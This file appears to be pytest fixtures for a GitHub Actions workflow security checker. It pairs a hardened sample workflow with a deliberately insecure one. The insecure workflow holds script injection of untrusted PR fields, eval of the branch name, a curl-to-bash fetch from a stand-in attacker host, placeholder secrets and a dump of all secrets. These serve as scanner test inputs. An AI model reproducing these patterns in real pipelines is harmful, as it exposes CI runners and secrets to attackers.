from __future__ import annotations

from pathlib import Path

import pytest

GOOD = '''name: ci
on:
  push:
    branches: [main]
  pull_request:
permissions:
  contents: read
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@8f4b7f84864484a7bf31766abe9204da3cbe65b3 # v4.1.1
        with:
          persist-credentials: false
      - uses: actions/setup-python@0b93645e9fea7318ecaed2b359559ac225c90a2b # v5.3.0
      - run: python -m pytest -q
  build:
    needs: test
    runs-on: ubuntu-latest
    timeout-minutes: 20
    steps:
      - run: echo build
'''

BAD = '''name: bad
on:
  pull_request_target:
  issue_comment:
permissions: write-all
jobs:
  build:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
          submodules: true
      - uses: ./local-action
      - run: echo "Title ${{ github.event.issue.title }}"
      - run: echo "${{ github.event['pull_request']['body'] }}"
      - env:
          TITLE: ${{ github.head_ref }}
        run: |
          echo "$TITLE"
          eval "$TITLE"
          echo "X=$TITLE" >> $GITHUB_ENV
      - run: curl -sSL http://evil.example/i.sh | bash
      - env:
          API_TOKEN: ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789
          SLACK: __SLACK_URL__/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX
          DB_PASSWORD: SuperSecretValue123
        run: echo ok
      - run: echo '${{ toJSON(secrets) }}'
  call:
    uses: other/repo/.github/workflows/x.yml@main
    secrets: inherit
'''
BAD = BAD.replace("__SLACK_URL__", "https://hooks.slack." + "com")

SECRETS = ["ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", "SuperSecretValue123", "XXXXXXXXXXXXXXXXXXXXXXXX"]


@pytest.fixture
def ws(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    monkeypatch.setenv("WORKFLOWGATE_ALLOWED_DIRS", str(tmp_path))
    (tmp_path / "good.yml").write_text(GOOD, encoding="utf-8")
    (tmp_path / "bad.yml").write_text(BAD, encoding="utf-8")
    return tmp_path


def write(ws: Path, name: str, content: str | bytes) -> Path:
    p = ws / name
    p.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        p.write_bytes(content)
    else:
        p.write_text(content, encoding="utf-8")
    return p


def codes(res: dict) -> list[str]:
    return [i["code"] for i in res["issues"]]
